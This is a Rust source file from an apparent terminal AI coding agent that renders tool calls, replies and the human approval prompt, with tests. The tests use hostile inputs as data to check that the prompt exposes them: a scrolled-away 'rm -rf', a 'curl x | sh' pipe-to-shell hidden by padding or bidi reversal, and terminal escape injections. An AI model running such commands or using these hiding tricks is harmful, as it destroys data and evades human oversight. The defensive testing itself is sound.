                            value.truncate(cut);
                            value.push('…');
                        }
                        let value = serde_json::Value::String(value).to_string();
                        write!(errors, " {key}={value}")?;
                    }
                    Some(value @ (serde_json::Value::Bool(_) | serde_json::Value::Number(_))) => {
                        write!(errors, " {key}={value}")?;
                    }
                    None if call.name == "list_files"
                        && input.as_ref().is_some_and(|v| v.is_object()) =>
                    {
                        write!(errors, " path=\".\"")?;
                    }
                    // Only the first input is required (hosted searches have none).
                    None | Some(serde_json::Value::Null)
                        if index > 0 || call.name == "web_search" =>
                    {
                        continue;
                    }
                    _ => write!(errors, " {key}=[invalid or unavailable]")?,
                }
                shown = true;
            }
            if !shown {
                write!(errors, " inputs=[redacted]")?;
            }
            writeln!(errors, "{}", style.paint(RESET))?;
            errors.flush()
        }
        AgentEvent::Tool(ToolEvent::Finished(call, outcome)) => {
            let prominent = matches!(
                outcome,
                ToolOutcome::Failed { .. } | ToolOutcome::Error { .. }
            );
            if !prominent {
                write!(errors, "{}", style.paint(DIM))?;
            }
            if style.tty {
                write!(errors, "    ")?;
            }
            match outcome {
                ToolOutcome::Success { output } => {
                    write!(errors, "result: {}", style.keyword(OK, "ok"))?;
                    match call.name.as_str() {
                        "bash" => write!(errors, " (exit_code=0)")?,
                        "read_file" | "web_fetch" => {
                            if let Some(content) = output.get("content").and_then(|v| v.as_str()) {
                                write!(errors, " ({} bytes)", content.len())?;
                            }
                        }
                        "code_search" => {
                            if let Some(count) = output.get("match_count").and_then(|v| v.as_u64())
                            {
                                write!(errors, " ({count} matching lines)")?;
                            }
                        }
                        "list_files" => {
                            if let Some(entries) = output.get("entries").and_then(|v| v.as_array())
                            {
                                write!(errors, " ({} entries)", entries.len())?;
                            }
                        }
                        // Which run reported, with several at once (#116).
                        "delegate" => {
                            if let Some(id) = output.get("id").and_then(|v| v.as_str()) {
                                write!(errors, " ({id})")?;
                            }
                        }
                        _ => {}
                    }
                    writeln!(errors)?;
                }
                ToolOutcome::Failed { output } => {
                    // Numbers only: streams can contain anything.
                    let number = |key| output.get(key).and_then(|v| v.as_i64());
                    write!(errors, "result: {}", style.keyword(BAD, "failed"))?;
                    match (number("exit_code"), number("signal")) {
                        (Some(code), _) => writeln!(errors, " (exit_code={code})")?,
                        (None, Some(signal)) => writeln!(errors, " (signal={signal})")?,
                        // web_fetch: the HTTP status, a number too.
                        (None, None) => match number("status") {
                            Some(status) => writeln!(errors, " (status={status})")?,
                            None => writeln!(errors)?,
                        },
                    }
                }
                ToolOutcome::Error { .. } => writeln!(
                    errors,
                    "{}: tool failed (details withheld)",
                    style.keyword(BAD, "error")
                )?,
                ToolOutcome::Rejected { .. } => writeln!(
                    errors,
                    "result: {} (details withheld)",
                    style.keyword(WARN, "rejected")
                )?,
                ToolOutcome::Interrupted {
                    reason,
                    side_effects_uncertain,
                    ..
                } => {
                    let status = if reason == "cancelled; not executed" {
                        "cancelled; not executed"
                    } else {
                        "interrupted"
                    };
                    writeln!(
                        errors,
                        "result: {} (side_effects_uncertain={side_effects_uncertain})",
                        style.keyword(WARN, status)
                    )?;
                }
            }
            write!(errors, "{}", style.paint(RESET))?;
            errors.flush()
        }
    }
}

/// The approval prompt is the safety boundary, so nothing in it may be invisible,
/// reordered, or scrolled away unnoticed (#36). Unlike `display_text`, this also
/// neutralizes tabs and Unicode format characters (zero-width, bidi controls),
/// prefixes every line so blank runs stay visible, and states the exact size.
/// With `color`, the `confirm:` header and the question are in the approval
/// color (#78) and the action is told apart from its frame: the `  | ` gutter
/// is dim, the first line has the tool's name in its hue (and bash's fixed
/// ` in <workspace>:` dim), so what is specific to this request (the command,
/// URL, path or diff) is what stands out; edit_file diff lines are tinted. All after neutralization, so color
/// never hides or alters a character.
pub(crate) fn prompt_text(action: &str, color: bool) -> String {
    let (ask, reset) = if color { (ASK, RESET) } else { ("", "") };
    let mut text = format!("{ask}confirm:{reset}\n");
    let mut replaced = false;
    let diff = color && action.starts_with("edit_file ");
    for (index, line) in action.split('\n').enumerate() {
        replaced |= line.contains(hidden);
        let line: String = line
            .chars()
            .map(|c| if hidden(c) { '\u{fffd}' } else { c })
            .collect();
        if !color {
            text.push_str(&format!("  | {line}\n"));
            continue;
        }
        text.push_str(&format!("{DIM}  | {UNDIM}"));
        // The first line names the tool: `bash in <workspace>:`.
        let name = line.find([' ', ':']).map_or(&*line, |end| &line[..end]);
        let tint = match line.as_bytes().first() {
            _ if index == 0 && TOOLS.iter().any(|(tool, _)| *tool == name) => {
                // bash's ` in <workspace>:` is the same every time; an edit's
                // path or a note's scope is part of what is being approved.
                let rest = &line[name.len()..];
                let dim = if rest.starts_with(" in ") { DIM } else { "" };
                text.push_str(&format!("\x1b[{TOOL}m{name}\x1b[39m{dim}{rest}{RESET}\n"));
                continue;
            }
            _ if !diff || index == 0 => "",
            Some(b'-') => "\x1b[31m",
            Some(b'+') => "\x1b[32m",
            _ => "",
        };
        text.push_str(&format!("{tint}{line}"));
        if !tint.is_empty() {
            text.push_str(RESET);
        }
        text.push('\n');
    }
    let lines = action.split('\n').count();
    let note = if replaced {
        "; contains control/invisible characters, shown as \u{fffd}"
    } else {
        ""
    };
    text + &format!(
        "{ask}approve the {lines}-line, {}-byte request above{note}? [y/N]{reset} ",
        action.len()
    )
}

/// Control characters other than `\n`, and invisible or direction-changing
/// ones (zero-width, bidi, format; #36): `prompt_text` shows them as U+FFFD,
/// and `remember` refuses a note that has any (#96).
pub(crate) fn hidden(c: char) -> bool {
    (c.is_control() && c != '\n')
        || matches!(c,
            '\u{ad}' | '\u{600}'..='\u{605}' | '\u{61c}' | '\u{6dd}' | '\u{70f}'
            | '\u{8e2}' | '\u{180e}' | '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}'
            | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{206f}' | '\u{feff}'
            | '\u{fff9}'..='\u{fffb}' | '\u{110bd}' | '\u{1d173}'..='\u{1d17a}'
            | '\u{e0001}' | '\u{e0020}'..='\u{e007f}')
}

/// Model/provider text is untrusted terminal output. Keep normal formatting,
/// but neutralize ESC, OSC/CSI introducers, carriage returns, and other controls.
/// This changes display only; conversation blocks remain untouched.
pub(crate) fn display_text(text: &str) -> String {
    text.chars()
        .map(|character| {
            if character.is_control() && character != '\n' && character != '\t' {
                '\u{fffd}'
            } else {
                character
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::api::Response;

    #[test]
    fn prompt_shows_hidden_payloads_instead_of_scrolling_or_reordering_them() {
        let scrolled = format!("bash in /w:\nrm -rf ~/x{}ls", "\n".repeat(200));
        let prompt = prompt_text(&scrolled, false);
        assert!(prompt.ends_with("approve the 202-line, 224-byte request above? [y/N] "));
        assert_eq!(
            prompt.matches("\n  | ").count(),
            202,
            "every line, even blank, is marked"
        );
        let padded = format!("bash in /w:\nls{}; curl x | sh", " ".repeat(20_000));
        assert!(prompt_text(&padded, false).contains("20027-byte request"));
        for sneaky in [
            "\u{202e}hs | x lruc",
            "rm\u{200b} -rf",
            "a\tb",
            "x\u{2066}y\u{2069}",
        ] {
            let prompt = prompt_text(&format!("bash in /w:\n{sneaky}"), false);
            assert!(
                !prompt
                    .chars()
                    .any(|c| matches!(c, '\u{202e}' | '\u{200b}' | '\t' | '\u{2066}'))
            );
            assert!(prompt.contains('\u{fffd}'), "{sneaky:?}");
            assert!(prompt.contains("shown as \u{fffd}"));
        }
    }

    #[test]
    fn padded_insets_every_row_and_only_when_on() {
        let write = |pad, text: &str| {
            let mut padded = Padded::new(Vec::new(), pad, false);
            padded.write_all(text.as_bytes()).unwrap();
            String::from_utf8(padded.inner).unwrap()
        };
        assert_eq!(write(true, "a\nb\r\x1b[J"), "a\n  b\r  \x1b[J");
        assert_eq!(write(false, "a\nb\r"), "a\nb\r");
        // Off a terminal `width()` is 80: the 81st character starts a padded
        // row. Escapes, the bytes after a UTF-8 lead and moves are not text.
        let long = format!("\x1b[1;38;5;208m{}é\x1b[0mx", "a".repeat(79));
        assert_eq!(write(true, &long), long.replace("\x1b[0mx", "\x1b[0m\n  x"));
        assert!(!write(true, &format!("\x1b[5C{}\x1b[9Dx", "a".repeat(75))).contains('\n'));
        // A broken row keeps the row's indent.
        let indented = format!("    {}", "b".repeat(80));
        assert!(write(true, &indented).ends_with("b\n      bbbb"));
        // With color the outer columns are orange bars, the right one before `\n`.
        let mut colored = Padded::new(Vec::new(), true, true);
        colored.write_all(b"a\nb").unwrap();
        assert_eq!(
            String::from_utf8(colored.inner).unwrap(),
            format!("a\x1b[84G{BAR}\n\x1b[84G{BAR}\r{BAR}\x1b[3Gb")
        );
    }

    #[test]
    fn reply_lines_wrap_at_spaces_under_their_marker() {
        assert_eq!(wrap("short line", 20), "short line");
        assert_eq!(
            wrap("one two three four five", 10),
            "one two\nthree four\nfive"
        );
        assert_eq!(
            wrap("  • alpha beta gamma", 12),
            "  • alpha\n    beta\n    gamma"
        );
        assert_eq!(
            wrap("12. alpha beta gamma", 12),
            "12. alpha\n    beta\n    gamma"
        );
        // Codes take no columns and stay put; an over-long word stays whole.
        assert_eq!(
            wrap("\x1b[1mbold\x1b[22m word extraordinarily", 10),
            "\x1b[1mbold\x1b[22m word\nextraordinarily"
        );
        // The hang never takes more than half the row.
        assert_eq!(wrap("        a b c d e f", 8), "    a b\n    c d\n    e f");
    }

    #[test]
    fn displayed_text_neutralizes_c0_del_and_c1_controls() {
        let controls: String = (0..=0x9f).filter_map(char::from_u32).collect();
        let displayed = display_text(&controls);
        assert!(
            displayed
                .chars()
                .all(|c| !c.is_control() || c == '\n' || c == '\t')
        );
        assert_eq!(display_text("résumé\n\t日本語"), "résumé\n\t日本語");
    }

    #[test]
    fn edit_diff_lines_are_tinted_only_with_color_and_still_neutralized() {
        let action = "edit_file a.rs:\n  keep\n- old\u{202e}\n+ new";
        let plain = prompt_text(action, false);
        assert!(!plain.contains('\x1b'));
        let colored = prompt_text(action, true);
        assert!(
            colored.contains("  | \x1b[22m\x1b[31m- old\u{fffd}\x1b[0m\n"),
            "{colored:?}"
        );
        assert!(colored.contains("  | \x1b[22m\x1b[32m+ new\x1b[0m\n"));
        assert!(colored.contains("\x1b[2m  | \x1b[22m  keep\n"));
        // The stated size is still the exact action, not the styled text.
        assert!(colored.contains(&format!("{}-byte", action.len())));
        // Only edits are tinted; the header and question are colored either way
        // (#78), the tool named in its hue, and the frame dim around the command.
        let bash = prompt_text("bash in /w:\n- x", true);
        assert_eq!(
            bash,
            "\x1b[1;38;5;220mconfirm:\x1b[0m\n\
             \x1b[2m  | \x1b[22m\x1b[38;5;208mbash\x1b[39m\x1b[2m in /w:\x1b[0m\n\
             \x1b[2m  | \x1b[22m- x\n\
             \x1b[1;38;5;220mapprove the 2-line, 15-byte request above? [y/N]\x1b[0m "
        );
        // A first line that names no tool is payload like any other.
        assert!(prompt_text("bashful in /w:\nx", true).contains("\x1b[22mbashful in /w:\n"));
        // An edit's path is part of the request, so it is not dimmed.
        assert!(colored.contains("\x1b[38;5;208medit_file\x1b[39m a.rs:\x1b[0m\n"));
        assert_eq!(
            approval_heading(Style::default(), "bash in /w:\nls"),
            "Approval needed · bash"
        );
        assert_eq!(
            approval_heading(Style::default(), "evil\u{1b}[2J:\nx"),
            "Approval needed"
        );
    }

    #[test]
    fn markdown_styles_replies_only_with_color() {
        let text = "# Title\n- a **b** `c`\n```\nlet x;\n```\n**open";
        assert_eq!(reply_text(Style::default(), text), text);
        let styled = reply_text(
            Style {
                color: true,
                ..Style::default()
            },
            text,
        );
        let lines: Vec<_> = styled.lines().collect();
        assert_eq!(lines[0], "\x1b[1;38;5;208mTitle\x1b[0m");
        assert_eq!(lines[1], "• a \x1b[1mb\x1b[22m \x1b[38;5;180mc\x1b[39m");
        assert_eq!(lines[3], "\x1b[38;5;180mlet x;\x1b[0m");
        assert_eq!(lines[5], "\x1b[1mopen\x1b[0m");
        // Controls in the reply are still neutralized before any styling.
        assert!(
            !reply_text(
                Style {
                    color: true,
                    ..Style::default()
                },
                "a\x1b[2Jb"
            )
            .contains("\x1b[2J")
        );
    }

    /// Strips the SGR codes `markdown` adds, leaving what the user reads.
    fn plain(styled: &str) -> String {
        let mut escape = false;
        let visible = styled.chars().filter(|&c| {
            let hidden = escape || c == '\x1b';
            escape = hidden && c != 'm';
            !hidden
        });
        visible.collect()
    }

    #[test]
    fn tables_align_and_stack_when_too_wide() {
        let text = "| Name | Count | Note |\n|:--|--:|---|\n| `a\\|b` | 3 | **x** |\n| long name | 12 |\nafter";
        // Plain output is untouched: pipes stay pipe-friendly.
        assert_eq!(reply_text(Style::default(), text), text);
        let wide = markdown(text, 80);
        assert_eq!(
            plain(&wide),
            "Name       Count  Note\n─────────  ─────  ────\na|b            3  x\nlong name     12\nafter"
        );
        assert!(wide.starts_with("\x1b[1mName\x1b[22m"));
        // Too narrow for the grid: one `header: value` block per row.
        assert_eq!(
            plain(&markdown(text, 20)),
            "Name: a|b\nCount: 3\nNote: x\n\nName: long name\nCount: 12\nNote: \nafter"
        );
        // No leading pipes, and an indented table keeps its indent.
        assert_eq!(
            plain(&markdown("  a | b\n  --|--\n  1 | 2", 80)),
            "  a  b\n  ─  ─\n  1  2"
        );
        // Not tables: no delimiter row, a column mismatch, or inside a fence.
        for raw in [
            "| a | b |\n| p | q |",
            "| a | b |\n|---|",
            "a | b\n---",
            "```\n|a|\n|-|\n```",
        ] {
            assert!(plain(&markdown(raw, 80)).contains('|'), "{raw}");
        }
        // A header with no rows, or at the very end of the text, is fine.
        assert_eq!(plain(&markdown("|a|\n|-|", 0)), "a\n─");
        assert_eq!(markdown("|a|", 80), "|a|");
    }

    #[test]
    fn links_quotes_rules_and_nested_lists_are_styled() {
        let see_at = |text: &str, width| plain(&markdown(text, width));
        let see = |text: &str| see_at(text, 80);
        assert_eq!(
            markdown("see [the `docs`](https://x.y/z) now", 80),
            "see \x1b[4mthe \x1b[38;5;180mdocs\x1b[39m\x1b[24m \x1b[38;5;75m(https://x.y/z)\x1b[39m now"
        );
        assert_eq!(see("[https://x.y](https://x.y)"), "https://x.y");
        // Malformed or unsupported links stay exactly as written.
        for raw in [
            "[a](",
            "[a]()",
            "[](u)",
            "[a] (u)",
            "[a](u v)",
            "a[1] = b(2)",
            "`[a](u)`",
        ] {
            assert_eq!(see(raw), raw.replace('`', ""), "{raw}");
        }
        assert_eq!(see("[a] then [b](u)"), "[a] then b (u)");
        assert_eq!(
            see("- a\n  - b\n    + c\n      * d\n1. e"),
            "• a\n  ◦ b\n    ▪ c\n      ▪ d\n1. e"
        );
        assert_eq!(see("> q **b**\n>> - nested\n>"), "│ q b\n│ │ • nested\n│ ");
        assert_eq!(
            see("---\n***\n--\n- - -"),
            format!("{0}\n{0}\n--\n• - -", "─".repeat(40))
        );
        assert_eq!(see_at("---", 5), "─────");
    }

    #[test]
    fn styling_never_passes_controls_through() {
        let color = Style {
            color: true,
            ..Style::default()
        };
        let hostile = "| a\x1b]0;t\x07 | b |\n|---|---|\n| \x1b[2J | [x\x1b[1m](http://h/\x1b]8;;evil\x07) |\n> \u{9b}31m\r";
        let styled = reply_text(color, hostile);
        // Every ESC left is one of ours: a short SGR sequence, nothing else.
        for (at, _) in styled.match_indices('\x1b') {
            let code = &styled[at + 1..];
            let end = code.find('m').unwrap();
            assert!(code.starts_with('[') && end <= 9, "{code:?}");
            assert!(code[1..end].chars().all(|c| c.is_ascii_digit() || c == ';'));
        }
        assert!(!styled.contains(['\x07', '\r', '\u{9b}']));
    }

    #[test]
    fn status_bar_fits_the_width_and_drops_the_hint_first() {
        let style = Style::default();
        assert_eq!(
            status_bar(style, &["m · ~/w".into(), "9 tokens".into()], "esc", 20),
            "  m · ~/w\n  9 tokens      esc"
        );
        assert_eq!(
            status_bar(style, &["model\nx".into(), "a".into()], "esc", 8),
            "  model\n  a"
        );
        assert_eq!(
            status_bar(style, &["a\nb".into(), String::new()], "", 80),
            "  a\u{fffd}b\n  "
        );
        // Three rows below the prompt row: the cursor comes back up three.
        assert_eq!(
            live_prompt("-\n", "> ", "-\nb\nc"),
            "\r\x1b[J-\n\n-\nb\nc\x1b[3A\r> "
        );
    }

    #[test]
    fn reply_block_is_a_gutter_on_a_terminal_and_a_label_otherwise() {
        assert_eq!(
            reply_block(Style::default(), "a\n\nb"),
            "Assistant: a\n\nb\n"
        );
        let tty = Style {
            tty: true,
            ..Style::default()
        };
        // Blank lines stay empty (no trailing spaces in copied text).
        assert_eq!(reply_block(tty, "a\n\nb"), "\n● a\n\n  b\n");
    }

    #[test]
    fn streamed_reply_prints_whole_paragraphs_and_adds_up_to_the_block() {
        let text = "intro\n\n| a | b |\n|---|---|\n| p | q |\n\n```\nx\n\ny\n```\n\n\nend";
        for style in [
            Style::default(),
            Style {
                tty: true,
                color: true,
                ..Style::default()
            },
        ] {
            let (mut stream, mut printed, mut early) = (ReplyStream::default(), String::new(), 0);
            for character in text.chars() {
                printed += &stream.push(style, &character.to_string());
                // Nothing of a table shows until all of it is there.
                assert!(!printed.contains('p') || printed.contains('q'));
                early = printed.len();
            }
            printed += &stream.finish(style, text);
            assert_eq!(printed, reply_block(style, text));
            assert!(early > 0 && early < printed.len());
            // A new reply starts clean.
            assert_eq!(stream.finish(style, "next"), reply_block(style, "next"));
        }
    }

    #[test]
    fn banner_puts_info_beside_pip_and_is_plain_without_color() {
        let info = ["Mr. Pip v1".to_string(), "model      m".to_string()];
        assert!(PIP.iter().all(|row| row.len() == 18));
        assert!(PIP_ASCII.iter().all(|row| row.len() < 12));
        let plain = banner(false, &info);
        assert!(!plain.contains('\x1b'));
        assert_eq!(plain.lines().count(), PIP_ASCII.len());
        assert!(plain.lines().nth(1).unwrap().ends_with("   Mr. Pip v1"));
        let colored = banner(true, &info);
        assert_eq!(colored.lines().count(), PIP.len() / 2);
        assert!(
            colored
                .lines()
                .nth(3)
                .unwrap()
                .ends_with("   \x1b[1mMr. Pip v1\x1b[0m")
        );
        assert!(colored.contains("\x1b[38;5;208m"));
    }

    #[test]
    fn verbose_shows_raw_tool_data_and_api_metadata_one_line_each() {
        use crate::tools::ToolCall;
        let call = ToolCall {
            call_id: "c1".into(),
            name: "bash".into(),
            arguments: json!({"command": "echo a\nb\u{1b}[2J"}).to_string(),
        };
        let outcome = ToolOutcome::Success {
            output: json!({"stdout": "line1\nline2\u{7}"}),
        };
        let reply: Response = serde_json::from_value(json!({
            "id": "r", "model": "m", "status": "completed",
            "output": [{"type": "message", "role": "assistant",
                "content": [{"type": "output_text", "text": "private-reply-text"}]}],
            "usage": {"input_tokens": 12, "output_tokens": 3}
        }))
        .unwrap();
        let events = || {
            [
                AgentEvent::Request(4),
                AgentEvent::Response(&reply),
                AgentEvent::Tool(ToolEvent::Requested(&call)),
                AgentEvent::Tool(ToolEvent::Finished(&call, &outcome)),
            ]
        };
        let (mut out, mut quiet) = (Vec::new(), Vec::new());
        for event in events() {
            display_event(event, Style::default(), &mut out, &mut quiet).unwrap();
        }
        let quiet = String::from_utf8(quiet).unwrap();
        assert!(!quiet.contains("verbose"), "{quiet}");
        // The command is shown on one line, with its controls neutralized.
        assert!(
            quiet.contains("tool: bash command=\"echo a\\nb\u{fffd}[2J\"\n"),
            "{quiet}"
        );

        let mut loud = Vec::new();
        for event in events() {
            display_event(
                event,
                Style {
                    verbose: true,
                    ..Style::default()
                },
                &mut out,
                &mut loud,
            )
            .unwrap();
        }
        assert!(out.is_empty());
        let loud = String::from_utf8(loud).unwrap();
        let verbose: Vec<_> = loud
            .lines()
            .filter(|l| l.starts_with("verbose: "))
            .collect();
        assert_eq!(verbose.len(), 4, "{loud}");
        assert_eq!(verbose[0], "verbose: api request (4 history items)");
        assert_eq!(
            verbose[1],
            "verbose: api response (status=completed, input_tokens=12, output_tokens=3, items=1)"
        );
        assert!(verbose[2].contains(r#"echo a\\nb\\u001b[2J"#), "{loud}");
        assert!(verbose[3].contains(r#"line1\nline2\u0007"#), "{loud}");
        assert!(!loud.contains('\u{1b}') && !loud.contains('\u{7}'));
        // Reply text is printed by the chat loop, not duplicated here.
        assert!(!loud.contains("private-reply-text"));
        // The normal lines still appear alongside.
        assert!(loud.contains("tool: bash command=\"echo a"));

        let error = ToolOutcome::Error {
            message: "private-error".into(),
        };
        let mut colored = Vec::new();
        let verbose_color = Style {
            verbose: true,
            color: true,
            ..Style::default()
        };
        for event in [
            AgentEvent::Tool(ToolEvent::Requested(&call)),
            AgentEvent::Tool(ToolEvent::Finished(&call, &outcome)),
            AgentEvent::Tool(ToolEvent::Finished(&call, &error)),
        ] {
            display_event(event, verbose_color, &mut out, &mut colored).unwrap();
        }
        let colored = String::from_utf8(colored).unwrap();
        let verbose: Vec<_> = colored
            .lines()
            .filter(|line| line.contains("verbose: "))
            .collect();
        assert_eq!(verbose.len(), 3, "{colored:?}");
        assert!(
            verbose[0].starts_with("\x1b[2mverbose: tool input "),
            "{verbose:?}"
        );
        assert!(verbose[0].ends_with("\x1b[0m"), "{verbose:?}");
        assert!(
            verbose[1].starts_with("\x1b[2mverbose: tool output "),
            "{verbose:?}"
        );
        assert!(verbose[1].ends_with("\x1b[0m"), "{verbose:?}");
        let error_line = verbose[2].trim_start_matches(RESET);
        assert!(
            error_line.starts_with("verbose: tool output "),
            "{verbose:?}"
        );
        assert!(!error_line.starts_with("\x1b[2m"), "{verbose:?}");
    }

    #[test]
    fn help_colors_only_leading_slash_commands_and_only_with_color() {
        let text = "/model [id]  show /it\nStart with // to\x1b[2J";
        assert_eq!(
            help_text(Style::default(), text),
            "/model [id]  show /it\nStart with // to\u{fffd}[2J"
        );
        let color = Style {
            color: true,
            ..Style::default()
        };
        assert_eq!(
            help_text(color, text),
            "\x1b[38;5;208m/model\x1b[39m [id]  show /it\nStart with // to\u{fffd}[2J"
        );
    }

    #[test]
    fn tool_keywords_are_colored_by_meaning_and_plain_without_color() {
        use crate::tools::ToolCall;
        let lines = |style: Style| {
            let mut call = ToolCall {
                call_id: "c".into(),
                name: "bash".into(),
                arguments: json!({"command": "shown-command"}).to_string(),
            };
            let (mut out, mut err) = (Vec::new(), Vec::new());
            let mut show =
                |event: AgentEvent<'_>| display_event(event, style, &mut out, &mut err).unwrap();
            show(AgentEvent::Tool(ToolEvent::Requested(&call)));
            for outcome in [
                ToolOutcome::Success { output: json!({}) },
                ToolOutcome::Failed {
                    output: json!({"exit_code": 2, "stderr": "private-stderr"}),
                },
                ToolOutcome::Error {
                    message: "private-error".into(),
                },
                ToolOutcome::Rejected {
                    reason: "private-denial".into(),
                },
                ToolOutcome::Interrupted {
                    output: json!("private-partial"),
                    reason: "private-reason".into(),
                    side_effects_uncertain: true,
                },
                ToolOutcome::Interrupted {
                    output: json!(null),
                    reason: "cancelled; not executed".into(),
                    side_effects_uncertain: false,
                },
            ] {
                show(AgentEvent::Tool(ToolEvent::Finished(&call, &outcome)));
            }
            call.name = "private-tool\u{1b}[31m".into();
            show(AgentEvent::Tool(ToolEvent::Requested(&call)));
            assert!(out.is_empty());
            String::from_utf8(err).unwrap()
        };
        let tty = Style {
            tty: true,
            ..Style::default()
        };
        let plain = lines(tty);
        assert!(!plain.contains('\x1b'), "{plain:?}");
        let colored = lines(Style { color: true, ..tty });
        assert!(!colored.contains("private-"), "{colored:?}");
        for line in [
            "\x1b[2m  ⎿ tool: \x1b[38;5;208mbash\x1b[39m command=\"shown-command\"\x1b[0m\n",
            "\x1b[2m    result: \x1b[38;5;180mok\x1b[39m (exit_code=0)\n",
            "    result: \x1b[38;5;196mfailed\x1b[39m (exit_code=2)\n",
            "    \x1b[38;5;196merror\x1b[39m: tool failed (details withheld)\n",
            "\x1b[2m    result: \x1b[38;5;211mrejected\x1b[39m (details withheld)\n",
            "\x1b[2m    result: \x1b[38;5;211minterrupted\x1b[39m (side_effects_uncertain=true)\n",
            "\x1b[2m    result: \x1b[38;5;211mcancelled; not executed\x1b[39m (side_effects_uncertain=false)\n",
            "\x1b[2m  ⎿ tool: \x1b[38;5;211m[unrecognized tool]\x1b[39m inputs=[redacted]",
        ] {
            assert!(colored.contains(line), "{line:?} not in {colored:?}");
        }
        let failed = colored
            .lines()
            .find(|line| line.contains("failed"))
            .unwrap()
            .trim_start_matches(RESET);
        assert!(failed.starts_with("    result: "), "{failed:?}");
        assert!(
            !failed.starts_with(DIM),
            "failed result unexpectedly dimmed"
        );
        let error = colored
            .lines()
            .find(|line| line.contains("tool failed (details withheld)"))
            .unwrap()
            .trim_start_matches(RESET);
        assert!(error.starts_with("    "), "{error:?}");
        assert!(!error.starts_with(DIM), "error unexpectedly dimmed");
        // Color adds escapes and nothing else: the text is the plain text.
        let mut stripped = colored.clone();
        for code in [
            "\x1b[38;5;208m",
            "\x1b[38;5;180m",
            "\x1b[38;5;196m",
            "\x1b[38;5;211m",
        ] {
            stripped = stripped.replace(code, "");
        }
        let stripped = stripped.replace("\x1b[39m", "");
        assert_eq!(stripped.replace("\x1b[2m", "").replace(RESET, ""), plain);
    }

    #[test]
    fn tool_display_allowlists_paths_counts_and_status_never_private_values() {
        use crate::tools::ToolCall;
        use serde_json::json;
        let controls: String = (0..=0x9f)
            .filter_map(char::from_u32)
            .filter(|c| c.is_control())
            .collect();
        let mut call = ToolCall {
            call_id: "private-call-id".into(), name: "read_file".into(),
            arguments: json!({"path":format!("src/{controls}file.rs"), "secret-key":"private-argument", "content":"private-input-content"}).to_string(),
        };
        let (mut out, mut err) = (Vec::new(), Vec::new());
        display_event(
            AgentEvent::Tool(ToolEvent::Requested(&call)),
            Style::default(),
            &mut out,
            &mut err,
        )
        .unwrap();
        let success = ToolOutcome::Success {
            output: json!({"content":"private-file-content", "token":"private-output"}),
        };
        display_event(
            AgentEvent::Tool(ToolEvent::Finished(&call, &success)),
            Style::default(),
            &mut out,
            &mut err,
        )
        .unwrap();
        for outcome in [
            ToolOutcome::Error {
                message: "private-error\u{1b}[2J".into(),
            },
            ToolOutcome::Rejected {
                reason: "private-denial".into(),
            },
            ToolOutcome::Interrupted {
                output: json!("private-partial"),
                reason: "private-reason".into(),
                side_effects_uncertain: true,
            },
        ] {
            display_event(
                AgentEvent::Tool(ToolEvent::Finished(&call, &outcome)),
                Style::default(),
                &mut out,
                &mut err,
            )
            .unwrap();
        }
        for name in [
            "bash",
            "edit_file",
            "code_search",
            "skill",
            "private-tool\u{1b}",
        ] {
            call.name = name.into();
            call.arguments = json!({"name":"private-skill", "path":"shown-write-path", "pattern":"shown-pattern", "command":"echo shown-command TOKEN=private-shell-token", "old_str":"private-old-content", "new_str":"private-new-content", "token":"private-credential"}).to_string();
            display_event(
                AgentEvent::Tool(ToolEvent::Requested(&call)),
                Style::default(),
                &mut out,
                &mut err,
            )
            .unwrap();
            display_event(
                AgentEvent::Tool(ToolEvent::Finished(&call, &success)),
                Style::default(),
                &mut out,
                &mut err,
            )
            .unwrap();
        }
        call.name = "list_files".into();
        call.arguments = "{}".into();
        display_event(
            AgentEvent::Tool(ToolEvent::Requested(&call)),
            Style::default(),
            &mut out,
            &mut err,
        )
        .unwrap();
        display_event(
            AgentEvent::Tool(ToolEvent::Finished(
                &call,
                &ToolOutcome::Success {
                    output: json!({"entries":["private-listed-path"], "secret":"private-output"}),
                },
            )),
            Style::default(),
            &mut out,
            &mut err,
        )
        .unwrap();
        let err = String::from_utf8(err).unwrap();
        assert!(out.is_empty());
        assert!(!err.contains("private-"), "{err}");
        assert!(!err.contains("secret"));
        assert!(err.contains("tool: read_file path=\"src/"));
        assert!(err.contains("result: ok (20 bytes)"));
        assert!(err.contains("result: ok (1 entries)"));
        assert!(err.contains("tool: list_files path=\".\""));
        // Edit paths are shown (the prompt shows them too); contents never are.
        assert!(err.contains("tool: edit_file path=\"shown-write-path\"\n"));
        // Listed inputs are shown with likely credentials redacted (#70);
        // unlisted ones and an unrecognized tool's inputs are not.
        assert!(err.contains("tool: bash command=\"echo shown-command TOKEN=[redacted]\"\n"));
        assert!(
            err.contains("tool: code_search pattern=\"shown-pattern\" path=\"shown-write-path\"\n")
        );
        // A registered tool is named even when its inputs stay hidden (#100).
        assert!(err.contains("tool: skill inputs=[redacted]\n"));
        assert!(err.contains("tool: [unrecognized tool] inputs=[redacted]\n"));
        assert!(err.contains("error: tool failed (details withheld)"));
        assert!(err.contains("result: rejected (details withheld)"));
        assert!(err.contains("result: interrupted (side_effects_uncertain=true)"));
        assert!(err.chars().all(|c| !c.is_control() || c == '\n'));
        assert_eq!(
            err.lines().count(),
            17,
            "each event occupies exactly one line"
        );
    }
}
